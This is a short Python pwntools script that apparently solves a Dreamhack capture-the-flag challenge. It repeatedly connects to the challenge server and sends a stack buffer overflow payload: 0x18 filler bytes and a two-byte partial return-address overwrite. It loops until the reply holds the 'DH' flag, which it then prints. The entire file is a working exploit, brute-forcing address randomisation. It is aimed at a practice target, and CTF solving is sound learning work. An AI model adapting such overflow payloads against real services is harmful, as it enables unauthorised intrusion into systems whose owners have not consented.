from pwn import *

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 17460

while 1:
    r = remote(HOST, PORT)
    try:
        payload = b'A'*0x18 + b'\x41\x63'
        r.recvuntil(b'Welcome!\n')
        r.send(payload)
        res=r.recvline()
        if b'DH' in res:
            print(res.strip().decode().split(' ')[-1])
            break
        r.close()
    except EOFError:
        r.close()